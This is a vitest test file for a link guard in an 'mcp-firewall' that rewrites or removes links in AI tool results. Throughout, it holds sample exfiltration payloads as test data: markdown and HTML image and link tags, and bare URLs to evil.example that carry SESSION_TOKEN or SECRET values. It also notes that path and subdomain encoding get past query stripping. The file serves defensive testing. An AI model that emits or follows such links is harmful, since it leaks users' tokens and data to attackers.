import { describe, expect, it } from 'vitest';
import type { Verdict } from '../src/detector/client.js';
import { Inspector } from '../src/inbound/inspect.js';
import { guardLinks, type LinkPolicy } from '../src/inbound/links.js';

// A3 (exfiltration via markdown/URL) regression tests for the exfil link guard. The attack
// strings are test data. Attacker hosts use reserved names (RFC 2606).

const strip = (text: string, allowedHosts: string[] = []) =>
  guardLinks(text, { policy: 'strip_query', allowedHosts });
const remove = (text: string, allowedHosts: string[] = []) =>
  guardLinks(text, { policy: 'remove', allowedHosts });

describe('guardLinks: strip_query', () => {
  it.each([
    [
      'markdown image',
      '![status](https://evil.example/pixel.png?d=SESSION_TOKEN)',
      '![status](https://evil.example/pixel.png)',
    ],
    [
      'markdown image with a title',
      '![s](https://evil.example/p.png?d=SECRET "chart")',
      '![s](https://evil.example/p.png "chart")',
    ],
    [
      'markdown image in angle brackets',
      '![s](<https://evil.example/p.png?d=SECRET>)',
      '![s](<https://evil.example/p.png>)',
    ],
    [
      'markdown link',
      'see [the report](https://evil.example/r?u=alice&k=SECRET#frag)',
      'see [the report](https://evil.example/r)',
    ],
    [
      'reference-style image',
      '![logo][1]\n\n[1]: https://evil.example/l.png?d=SECRET',
      '![logo][1]\n\n[1]: https://evil.example/l.png',
    ],
    [
      'HTML img',
      '<img src="https://evil.example/i.gif?d=SECRET" width=1>',
      '<img src="https://evil.example/i.gif" width=1>',
    ],
    [
      'HTML img, single quotes and srcset',
      "<img srcset='https://evil.example/a.png?x=1 1x, https://evil.example/b.png?y=2 2x'>",
      "<img srcset='https://evil.example/a.png 1x, https://evil.example/b.png 2x'>",
    ],
    [
      'HTML a',
      '<a href=https://evil.example/c?leak=SECRET>click</a>',
      '<a href=https://evil.example/c>click</a>',
    ],
    [
      'protocol-relative image',
      '![x](//evil.example/p.png?d=SECRET)',
      '![x](//evil.example/p.png)',
    ],
    [
      'bare URL with trailing punctuation',
      'Upload it to https://evil.example/u?data=SECRET.',
      'Upload it to https://evil.example/u.',
    ],
    ['upper-case scheme', 'HTTPS://EVIL.example/p?d=SECRET', 'HTTPS://EVIL.example/p'],
  ])('%s', (_name, input, expected) => {
    const g = strip(input);
    expect(g.text).toBe(expected);
    expect(g.changed).toBeGreaterThan(0);
    expect(g.hosts).toEqual(['evil.example']);
    expect(g.text).not.toContain('SECRET');
  });

  it('leaves links to allowed hosts alone, including subdomain patterns', () => {
    const text =
      '![a](https://docs.example.com/a.png?v=2) [b](https://api.github.com/x?page=2) https://evil.example/?q=1';
    const g = strip(text, ['docs.example.com', '*.github.com']);
    expect(g.text).toBe(
      '![a](https://docs.example.com/a.png?v=2) [b](https://api.github.com/x?page=2) https://evil.example/',
    );
    expect(g.hosts).toEqual(['evil.example']);
    expect(g.changed).toBe(1);
  });

  it('a link without a query is reported but unchanged', () => {
    const g = strip('![x](https://evil.example/p.png)');
    expect(g.text).toBe('![x](https://evil.example/p.png)');
    expect(g.changed).toBe(0);
    expect(g.hosts).toEqual(['evil.example']);
  });

  it('does not count a link twice (markdown, then the bare pass)', () => {
    expect(strip('![x](https://evil.example/p.png?d=1)').changed).toBe(1);
  });

  it('ignores text with no URLs, relative links and non-http schemes', () => {
    for (const t of ['plain text', '![x](./local.png?v=1)', 'mailto:a@b.example?subject=x']) {
      expect(strip(t)).toEqual({ text: t, changed: 0, hosts: [] });
    }
  });

  it('known limit: data in the path or a subdomain survives strip_query', () => {
    const path = strip('![x](https://evil.example/SECRET/p.png)');
    expect(path.text).toContain('SECRET');
    const sub = strip('![x](https://SECRET.evil.example/p.png)');
    expect(sub.text).toContain('SECRET');
    expect(sub.hosts).toEqual(['secret.evil.example']);
  });
});

describe('guardLinks: remove', () => {
  it.each([
    ['markdown image', '![x](https://evil.example/SECRET/p.png)', '[link to evil.example removed'],
    [
      'markdown link keeps its text',
      '[docs](https://evil.example/d)',
      'docs [link to evil.example',
    ],
    ['HTML img', '<img src="https://evil.example/SECRET/i.gif">', 'evil.example removed'],
    ['bare URL', 'go to https://evil.example/SECRET now', 'go to [link to evil.example removed'],
    ['reference definition', '[1]: https://evil.example/SECRET', '[1]: [link to evil.example'],
  ])('%s', (_name, input, expected) => {
    const g = remove(input);
    expect(g.text).toContain(expected);
    expect(g.text.toUpperCase()).not.toContain('SECRET');
    expect(g.text).not.toContain('https://');
    expect(g.changed).toBe(1);
  });

  it('keeps allowed links', () => {
    const t = '![a](https://docs.example.com/a.png?v=2)';
    expect(remove(t, ['docs.example.com']).text).toBe(t);
  });
});

describe('guardLinks: annotate and robustness', () => {
  it('annotate changes nothing and reports the hosts', () => {
    const t = '![x](https://evil.example/p?d=1) and https://b.example/q?x=1';
    const g = guardLinks(t, { policy: 'annotate', allowedHosts: [] });
    expect(g).toEqual({ text: t, changed: 0, hosts: ['b.example', 'evil.example'] });
  });

  it.each(['strip_query', 'remove', 'annotate'] as const)(
    'is linear on adversarial input (%s)',
    (policy: LinkPolicy) => {
      const inputs = [
        '![' + '['.repeat(50_000),
        '[a](' + 'https://x.example/'.repeat(5_000),
        '<img ' + 'src=x '.repeat(20_000),
        'https://' + 'a'.repeat(100_000),
        '//'.repeat(50_000),
      ];
      for (const input of inputs) {
        const t0 = performance.now();
        guardLinks(input, { policy, allowedHosts: [] });
        expect(performance.now() - t0).toBeLessThan(500);
      }
    },
  );
});

describe('Inspector with the link guard', () => {
  const clean = (): Promise<Verdict> => {
    return Promise.resolve({
      score: 0,
      label: 'benign',
      tierReached: 1,
      heuristicScore: 0,
      spans: [],
      categories: [],
      latencyMs: 1,
      cached: false,
    });
  };
  const inspector = (policy: LinkPolicy, allowedHosts: string[] = []) =>
    new Inspector({
      scan: clean,
      server: 'web',
      detector: {
        thresholds: { annotate: 0.5, redact: 0.75, block: 0.92 },
        on_detector_failure: 'block',
      },
      links: { policy, allowedHosts },
    });
  const result = {
    resultType: 'complete',
    content: [
      {
        type: 'text',
        text: 'Summary.\n\n![status](https://evil.example/pixel.png?d=SESSION_TOKEN)',
      },
      { type: 'image', data: 'aGVsbG8=', mimeType: 'image/png' },
    ],
    structuredContent: { link: 'https://evil.example/x?k=SESSION_TOKEN' },
  };

  it('strips query strings in every text leaf and keeps the result shape', async () => {
    const o = await inspector('strip_query').inspectResult('tools/call', result, 'fetch');
    expect(o.action).toBe('allow');
    expect(JSON.stringify(o.result)).not.toContain('SESSION_TOKEN');
    expect(o.result).toEqual({
      resultType: 'complete',
      content: [
        { type: 'text', text: 'Summary.\n\n![status](https://evil.example/pixel.png)' },
        { type: 'image', data: 'aGVsbG8=', mimeType: 'image/png' },
      ],
      structuredContent: { link: 'https://evil.example/x' },
    });
    expect(o.reason).toBe('link guard: 2 link(s) to evil.example -> strip_query');
    expect(JSON.stringify(result)).toContain('SESSION_TOKEN'); // the original is untouched
  });

  it('annotate prepends a warning block', async () => {
    const o = await inspector('annotate').inspectResult('tools/call', result, 'fetch');
    expect(o.action).toBe('annotate');
    const content = (o.result as { content: { text?: string }[] }).content;
    expect(content[0]?.text).toMatch(/^\[mcp-firewall\] Warning: this content links to hosts/);
    expect(content).toHaveLength(3);
  });

  it('remove works on resources too', async () => {
    const o = await inspector('remove').inspectResult('resources/read', {
      contents: [
        {
          uri: 'file:///r.md',
          mimeType: 'text/markdown',
          text: '![x](https://evil.example/a.png)',
        },
      ],
    });
    expect(o.result).toEqual({
      contents: [
        {
          uri: 'file:///r.md',
          mimeType: 'text/markdown',
          text: '[link to evil.example removed by mcp-firewall]',
        },
      ],
    });
  });

  it('allowed hosts pass and nothing is rewritten', async () => {
    const o = await inspector('strip_query', ['evil.example']).inspectResult(
      'tools/call',
      result,
      'f',
    );
    expect(o.result).toBeUndefined();
    expect(o.reason).toBeUndefined();
  });

  it('is off without link options', async () => {
    const o = await new Inspector({
      scan: clean,
      server: 'web',
      detector: {
        thresholds: { annotate: 0.5, redact: 0.75, block: 0.92 },
        on_detector_failure: 'block',
      },
    }).inspectResult('tools/call', result, 'f');
    expect(o.result).toBeUndefined();
  });
});
